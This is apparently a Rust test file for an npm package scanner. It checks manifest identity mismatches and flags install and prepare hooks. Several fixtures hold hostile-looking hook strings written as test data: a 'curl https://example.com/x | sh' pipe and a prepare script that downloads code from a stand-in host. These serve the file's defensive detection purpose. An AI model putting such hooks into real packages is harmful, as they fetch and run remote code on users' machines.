use super::super::*;
use super::{identity_mismatches, write_artifact};
use antibluff_core::Severity;

#[test]
fn only_a_manifest_next_to_package_json_speaks_for_the_package() {
    let code = "module.exports = function add(a, b) { return a + b; };\n";
    let clone = write_artifact(
        "crypto-javascript",
        "1.0.0",
        &[
            (
                "package/package.json",
                r#"{"name":"crypto-javascript","version":"1.0.0","main":"index.js"}"#,
            ),
            ("package/bower.json", r#"{"name":"crypto-js"}"#),
            ("package/index.js", code),
        ],
    );
    assert_eq!(
        identity_mismatches(&clone),
        vec!["package/bower.json".to_string()]
    );

    let vendored = write_artifact(
        "bower",
        "1.8.14",
        &[
            (
                "package/package.json",
                r#"{"name":"bower","version":"1.8.14","main":"index.js"}"#,
            ),
            (
                "package/bower_components/jsonrpc/bower.json",
                r#"{"name":"kurento-jsonrpc"}"#,
            ),
            ("package/index.js", code),
        ],
    );
    assert!(identity_mismatches(&vendored).is_empty());

    let respelled = write_artifact(
        "murmurhash3js",
        "3.0.1",
        &[
            (
                "package/package.json",
                r#"{"name":"murmurhash3js","version":"3.0.1","main":"index.js"}"#,
            ),
            ("package/bower.json", r#"{"name":"murmurHash3js"}"#),
            ("package/index.js", code),
        ],
    );
    assert!(identity_mismatches(&respelled).is_empty());
}

#[test]
fn package_identity_ignores_case_separators_and_a_js_suffix() {
    assert!(same_package_identity("murmurhash3js", "murmurHash3js"));
    assert!(same_package_identity(
        "socket.io-client",
        "socket_io-client"
    ));
    assert!(same_package_identity("moment", "momentjs"));
    assert!(same_package_identity("@scope/chart", "chart.js"));
    assert!(same_package_identity("serialport", "node-serialport"));
    assert!(!same_package_identity("crypto-javascript", "crypto-js"));
    assert!(!same_package_identity("lodash", "lodahs"));
    assert!(!same_package_identity("js", "node"));
}

#[test]
fn a_hook_that_only_runs_the_build_toolchain_says_so_in_its_title() {
    let title_of = |install: &str| {
        let manifest = serde_json::json!({"name": "addon", "scripts": {"install": install}});
        analyze_package_json("package/package.json", &manifest.to_string())
            .findings
            .into_iter()
            .find(|f| f.rule_id == "MANIFEST-NPM-HOOK-001")
            .map(|f| f.title)
            .unwrap()
    };
    assert!(
        title_of("node-gyp-build 'node-gyp rebuild -j 4' || node-gyp rebuild --release")
            .ends_with(NATIVE_BUILD_HOOK_SUFFIX)
    );
    assert!(title_of("prebuild-install || node-gyp rebuild").ends_with(NATIVE_BUILD_HOOK_SUFFIX));
    assert!(title_of("node-gyp-build-optional-packages").ends_with(NATIVE_BUILD_HOOK_SUFFIX));
    assert!(!title_of("node ./scripts/install.js").ends_with(NATIVE_BUILD_HOOK_SUFFIX));
    assert!(
        !title_of("node-gyp rebuild && curl https://example.com/x | sh")
            .ends_with(NATIVE_BUILD_HOOK_SUFFIX)
    );
}

#[test]
fn prepare_that_only_writes_a_local_file_is_not_an_install_hook() {
    let finding = |scripts: serde_json::Value| {
        let manifest = serde_json::json!({"name": "lib", "scripts": scripts});
        analyze_package_json("package/package.json", &manifest.to_string())
            .findings
            .into_iter()
            .find(|f| f.rule_id == "MANIFEST-NPM-HOOK-001")
    };
    assert!(finding(serde_json::json!({
        "prepare": "tsc && node -e \"require('fs').writeFileSync('out/cjs/package.json', JSON.stringify({ type: 'commonjs' }) + '\\n')\""
    }))
    .is_none());
    let bad = finding(serde_json::json!({
        "prepare": "node -e \"require('https').get('http://x.test/p').pipe(require('fs').createWriteStream('x.js'))\""
    }))
    .expect("download in prepare");
    assert_eq!(bad.severity, Severity::Critical);
}
